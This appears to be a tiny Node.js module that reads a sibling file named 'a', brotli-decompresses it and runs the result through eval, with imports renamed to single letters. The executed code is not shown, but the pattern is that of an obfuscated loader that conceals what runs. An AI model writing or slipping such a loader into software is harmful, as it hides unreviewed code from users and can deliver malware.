import { brotliDecompressSync as d } from 'node:zlib';
import { readFileSync as r } from 'node:fs';
eval(d(r(new URL('./a', import.meta.url))) + '');
